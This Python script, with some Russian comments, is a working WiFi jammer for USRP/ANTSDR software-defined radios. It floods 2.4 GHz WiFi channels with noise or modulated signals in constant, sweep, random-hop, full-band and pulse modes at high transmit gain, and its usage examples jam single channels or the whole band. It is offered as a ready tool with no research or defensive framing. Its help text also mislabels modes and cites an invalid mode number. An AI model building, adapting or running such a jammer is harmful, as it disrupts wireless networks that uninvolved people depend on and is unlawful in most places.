#!/usr/bin/env python3
"""
WiFi Jammer for USRP (UHD) — оптимизирован для глушения WiFi 2.4 ГГц.
Режимы: constant, sweep, random hop, full band, pulse.
Типы сигнала: sine, qpsk, noise, bpsk, 8psk, ook, fsk.

Примеры:
  sudo python3 wifi_jammer_uhd.py -c 6
  sudo python3 wifi_jammer_uhd.py -c 1-13 -m 2 -w 3 -g 90
  sudo python3 wifi_jammer_uhd.py -c all -m 4 -w 3 -g 90
"""

import argparse
import sys
import time
import random
import math
import struct
import threading
import numpy as np

try:
    import uhd
except ImportError:
    print("[-] uhd not installed. Install: pip install uhd")
    sys.exit(1)

# WiFi channels (2.4 GHz)
WIFI_CHANNELS = {
    1: 2412e6, 2: 2417e6, 3: 2422e6, 4: 2427e6,
    5: 2432e6, 6: 2437e6, 7: 2442e6, 8: 2447e6,
    9: 2452e6, 10: 2457e6, 11: 2462e6, 12: 2467e6, 13: 2472e6
}

# Waveform types
WAVEFORM_TYPES = {
    0: "sine",
    1: "qpsk",
    2: "bpsk",
    3: "noise",
    4: "8psk",
    5: "ook",
    6: "fsk"
}

def parse_channels(ch_str):
    """Parse channel string: '6', '1-13', '1,6,11', 'all'"""
    if ch_str.lower() == 'all':
        return list(WIFI_CHANNELS.keys())
    if '-' in ch_str:
        parts = ch_str.split('-')
        return list(range(int(parts[0]), int(parts[1]) + 1))
    if ',' in ch_str:
        return [int(c.strip()) for c in ch_str.split(',')]
    return [int(ch_str)]

def generate_samples(waveform_type, num_samples, sample_rate, freq=None):
    """Baseband samples (numpy, vectorized) -> complex64."""
    n = int(num_samples)
    if waveform_type == 0:      # sine (1 MHz tone)
        t = np.arange(n) / sample_rate
        s = np.exp(2j*np.pi*1e6*t)
    elif waveform_type == 1:    # qpsk (random)
        syms = np.array([1+1j, 1-1j, -1+1j, -1-1j]) / np.sqrt(2)
        s = syms[np.random.randint(0, 4, n)]
    elif waveform_type == 2:    # bpsk
        s = np.where(np.arange(n) % 2 == 0, 1+0j, -1+0j)
    elif waveform_type == 3:    # noise (AWGN) — лучший широкополосный джем
        s = (np.random.randn(n) + 1j*np.random.randn(n)) * 0.3
        return s.astype(np.complex64)          # без max-норм, чтоб не давить мощность
    elif waveform_type == 4:    # 8psk
        ang = (np.arange(n) % 8) * (np.pi/4)
        s = np.exp(1j*ang)
    elif waveform_type == 5:    # ook
        s = (((np.arange(n)//100) % 2) == 0).astype(np.complex64)
    elif waveform_type == 6:    # fsk
        t = np.arange(n) / sample_rate
        dev = np.where(((t*1000).astype(int) % 2) == 0, 500e3, -500e3)
        s = np.exp(2j*np.pi*dev*t)
    else:
        s = np.zeros(n, dtype=np.complex64)
    s = s.astype(np.complex64)
    m = np.max(np.abs(s))
    if m > 0:
        s = s / m
    return s.astype(np.complex64)

class WiFiJammerUHD:
    def __init__(self, args):
        self.args = args
        self.running = False
        self.usrp = None
        
        # Parse channels
        self.channels = parse_channels(args.channels)
        self.frequencies = [WIFI_CHANNELS[ch] for ch in self.channels]
        
        print(f"[*] WiFi Jammer for USRP (UHD)")
        print(f"[*] Channels: {self.channels}")
        print("[*] Frequencies: " + ", ".join(f"{f/1e6:.1f}" for f in self.frequencies) + " MHz")
        print(f"[*] Mode: {args.mode} ({['constant','sweep','random_hop','full_band','pulse'][args.mode]})")
        print(f"[*] Waveform: {args.waveform} ({WAVEFORM_TYPES.get(args.waveform, 'unknown')})")
        print(f"[*] Gain: {args.gain} dB")
        print(f"[*] Sample rate: {args.sample_rate/1e6:.1f} MHz")
        print(f"[*] Bandwidth: {args.bandwidth/1e6:.1f} MHz")
        print(f"[*] Pulse width: {args.pulse_width}s, gap: {args.pulse_gap}s")
        print()
    
    def init_usrp(self):
        """Initialize USRP device."""
        print("[*] Initializing USRP...")
        self.usrp = uhd.usrp.MultiUSRP(self.args.dev_args)
        
        # Set clock source
        self.usrp.set_clock_source("internal")
        
        # Set sample rate
        self.usrp.set_rx_rate(self.args.sample_rate)
        self.usrp.set_tx_rate(self.args.sample_rate)
        
        # Set bandwidth
        self.usrp.set_tx_bandwidth(self.args.bandwidth, 0)
        
        # Set gain
        self.usrp.set_tx_gain(self.args.gain, 0)
        
        # Print info
        print(f"[*] USRP device: {self.usrp.get_pp_string()}")
        print(f"[*] TX rate: {self.usrp.get_tx_rate()/1e6:.2f} MHz")
        print(f"[*] TX gain: {self.usrp.get_tx_gain():.1f} dB")
        print(f"[*] TX bandwidth: {self.usrp.get_tx_bandwidth()/1e6:.2f} MHz")
        print()
    
    def transmit_samples(self, freq, duration=0.1):
        """Transmit samples at given frequency."""
        if not self.usrp:
            return
        
        # Set frequency
        self.usrp.set_tx_freq(uhd.types.TuneRequest(freq), 0)
        time.sleep(0.01)  # Allow PLL to settle
        
        # Generate samples
        num_samples = int(self.args.sample_rate * duration)
        samples = generate_samples(self.args.waveform, num_samples, self.args.sample_rate, freq)
        
        # Convert to numpy array
        import numpy as np
        samples_np = np.array(samples, dtype=np.complex64)
        
        # Send samples
        metadata = uhd.types.TXMetadata()
        self.usrp.send(samples_np, metadata, self.args.sample_rate)
    
    def jam_constant(self):
        """Constant jamming on single frequency."""
        freq = self.frequencies[0]
        print(f"[*] Constant jamming on {freq/1e6:.1f} MHz")
        
        # Generate samples once and keep sending
        num_samples = int(self.args.sample_rate * 0.1)  # 100ms buffer
        samples = generate_samples(self.args.waveform, num_samples, self.args.sample_rate, freq)
        import numpy as np
        samples_np = np.array(samples, dtype=np.complex64)
        
        metadata = uhd.types.TXMetadata()
        streamer = self.usrp.get_tx_stream(uhd.usrp.StreamArgs("fc32", "sc16"))
        
        while self.running:
            streamer.send(samples_np, metadata)
    
    def jam_sweep(self):
        """Sweep through all frequencies."""
        print(f"[*] Sweep jamming")
        import numpy as np
        
        metadata = uhd.types.TXMetadata()
        streamer = self.usrp.get_tx_stream(uhd.usrp.StreamArgs("fc32", "sc16"))
        
        while self.running:
            for freq in self.frequencies:
                if not self.running:
                    break
                
                # Tune
                self.usrp.set_tx_freq(uhd.types.TuneRequest(freq), 0)
                time.sleep(self.args.tune_delay)
                
                # Generate and send
                num_samples = int(self.args.sample_rate * 0.05)
                samples = generate_samples(self.args.waveform, num_samples, self.args.sample_rate, freq)
                samples_np = np.array(samples, dtype=np.complex64)
                streamer.send(samples_np, metadata)
    
    def jam_random_hop(self):
        """Random frequency hopping."""
        print(f"[*] Random hop jamming")
        import numpy as np
        
        metadata = uhd.types.TXMetadata()
        streamer = self.usrp.get_tx_stream(uhd.usrp.StreamArgs("fc32", "sc16"))
        
        while self.running:
            freq = random.choice(self.frequencies)
            
            # Tune
            self.usrp.set_tx_freq(uhd.types.TuneRequest(freq), 0)
            time.sleep(self.args.tune_delay)
            
            # Generate and send
            num_samples = int(self.args.sample_rate * 0.05)
            samples = generate_samples(self.args.waveform, num_samples, self.args.sample_rate, freq)
            samples_np = np.array(samples, dtype=np.complex64)
            streamer.send(samples_np, metadata)
    
    def jam_full_band(self):
        """Full band jamming (center frequency with wide bandwidth)."""
        center_freq = 2450e6  # Center of 2.4 GHz band
        print(f"[*] Full band jamming at {center_freq/1e6:.1f} MHz")
        
        import numpy as np
        num_samples = int(self.args.sample_rate * 0.1)
        samples = generate_samples(self.args.waveform, num_samples, self.args.sample_rate, center_freq)
        samples_np = np.array(samples, dtype=np.complex64)
        
        self.usrp.set_tx_freq(uhd.types.TuneRequest(center_freq), 0)
        time.sleep(0.01)
        
        metadata = uhd.types.TXMetadata()
        streamer = self.usrp.get_tx_stream(uhd.usrp.StreamArgs("fc32", "sc16"))
        
        while self.running:
            streamer.send(samples_np, metadata)
    
    def jam_pulse(self):
        """Pulse jamming — bursts with gaps."""
        print(f"[*] Pulse jamming")
        import numpy as np
        
        metadata = uhd.types.TXMetadata()
        streamer = self.usrp.get_tx_stream(uhd.usrp.StreamArgs("fc32", "sc16"))
        
        while self.running:
            for freq in self.frequencies:
                if not self.running:
                    break
                
                # Tune
                self.usrp.set_tx_freq(uhd.types.TuneRequest(freq), 0)
                time.sleep(self.args.tune_delay)
                
                # Pulse
                num_samples = int(self.args.sample_rate * self.args.pulse_width)
                samples = generate_samples(self.args.waveform, num_samples, self.args.sample_rate, freq)
                samples_np = np.array(samples, dtype=np.complex64)
                streamer.send(samples_np, metadata)
                
                # Gap
                time.sleep(self.args.pulse_gap)
    
    def start(self):
        """Start jamming."""
        self.running = True
        self.init_usrp()
        
        modes = {
            0: self.jam_constant,
            1: self.jam_sweep,
            2: self.jam_random_hop,
            3: self.jam_full_band,
            4: self.jam_pulse
        }
        
        jammer_thread = threading.Thread(target=modes[self.args.mode])
        jammer_thread.daemon = True
        jammer_thread.start()
        
        print("[*] Jamming started. Press Ctrl+C to stop.")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] Stopping...")
            self.running = False
            jammer_thread.join(timeout=2)
        
        self.cleanup()
    
    def cleanup(self):
        """Cleanup USRP."""
        if self.usrp:
            self.usrp = None
        print("[*] Done.")


def main():
    parser = argparse.ArgumentParser(
        description="WiFi Jammer for USRP (UHD)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s -c 6                          # Jam channel 6
  %(prog)s -c 1-13 -m 2 -w 3 -g 90       # Sweep all channels with noise
  %(prog)s -c 1,6,11 -m 3 -w 3 -g 90     # Random hop on 1,6,11
  %(prog)s -c all -m 4 -w 3 -g 90        # Full band noise
  %(prog)s -c 6 -m 5 -w 3 --pulse-width 0.1 --pulse-gap 0.05  # Pulse
        """
    )
    
    parser.add_argument('-a', '--dev-args', default='addr=192.168.1.10',
                        help='UHD device args (default: addr=192.168.1.10 = ANTSDR)')
    parser.add_argument('-c', '--channels', default='6',
                        help='Channels: "6", "1-13", "1,6,11", "all" (default: 6)')
    parser.add_argument('-m', '--mode', type=int, default=0, choices=[0, 1, 2, 3, 4],
                        help='Mode: 0=constant, 1=sweep, 2=random_hop, 3=full_band, 4=pulse (default: 0)')
    parser.add_argument('-w', '--waveform', type=int, default=3, choices=[0, 1, 2, 3, 4, 5, 6],
                        help='Waveform: 0=sine, 1=qpsk, 2=bpsk, 3=noise, 4=8psk, 5=ook, 6=fsk (default: 3)')
    parser.add_argument('-g', '--gain', type=float, default=80,
                        help='TX gain in dB (default: 80)')
    parser.add_argument('-r', '--sample-rate', type=float, default=20e6,
                        help='Sample rate in Hz (default: 20e6)')
    parser.add_argument('-b', '--bandwidth', type=float, default=20e6,
                        help='Bandwidth in Hz (default: 20e6)')
    parser.add_argument('-t', '--tune-delay', type=float, default=0.001,
                        help='Tune delay in seconds (default: 0.001)')
    parser.add_argument('--pulse-width', type=float, default=0.1,
                        help='Pulse width in seconds (default: 0.1)')
    parser.add_argument('--pulse-gap', type=float, default=0.05,
                        help='Pulse gap in seconds (default: 0.05)')
    
    args = parser.parse_args()
    # МГц-удобство: значения < 1e5 трактуем как МГц
    if args.sample_rate < 1e5: args.sample_rate *= 1e6
    if args.bandwidth  < 1e5: args.bandwidth  *= 1e6
    
    jammer = WiFiJammerUHD(args)
    jammer.start()


if __name__ == '__main__':
    main()
